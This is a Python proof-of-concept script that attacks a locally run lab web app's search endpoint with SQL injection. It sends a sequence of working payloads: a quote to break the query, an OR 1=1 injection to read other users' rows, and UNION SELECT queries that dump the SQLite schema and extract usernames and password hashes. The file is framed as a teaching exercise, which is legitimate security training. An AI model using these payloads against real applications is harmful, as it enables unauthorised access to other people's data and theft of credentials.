"""Proof of concept: SQL injection against the lab search endpoint.

Run the lab first (vulnerable_app.py), then:  python sqli_poc.py
"""

import json
import urllib.error
import urllib.parse
import urllib.request

BASE = "http://127.0.0.1:8200/search?q="


def get(payload: str):
    url = BASE + urllib.parse.quote(payload, safe="")
    try:
        with urllib.request.urlopen(url, timeout=5) as resp:
            return resp.status, json.loads(resp.read())
    except urllib.error.HTTPError as err:
        return err.code, json.loads(err.read())


def show(title: str, payload: str, note: str) -> None:
    status, body = get(payload)
    print(f"\n--- {title} ---")
    print(f"payload sent : {payload!r}")
    print(f"note         : {note}")
    print(f"HTTP status  : {status}")
    if "rows" in body:
        print(f"SQL run      : {body['query']}")
        for row in body["rows"]:
            print(f"  row        : {row}")
    else:
        print(f"SQL run      : {body.get('query')}")
        print(f"error        : {body.get('error')}")


def main() -> None:
    show(
        "1. Normal search (baseline)",
        "Bank",
        "Should return only alice's 'Bank' entry. This is what a normal user sees.",
    )
    show(
        "2. Break the SQL with a single quote",
        "'",
        "A syntax error in the response proves user input reaches the SQL parser.",
    )
    show(
        "3. Boolean injection: read other users' data",
        "x' OR 1=1 --",
        "Closes the string, adds OR 1=1, comments out the rest. Returns bob's entries too.",
    )
    show(
        "4. UNION injection: dump the schema",
        "zzz' UNION SELECT 1, name, sql FROM sqlite_master --",
        "Reads table definitions from SQLite's internal table.",
    )
    show(
        "5. UNION injection: steal password hashes",
        "zzz' UNION SELECT id, username, password_hash FROM users --",
        "Reads the users table. In the real app this would be the login hash table.",
    )


if __name__ == "__main__":
    main()
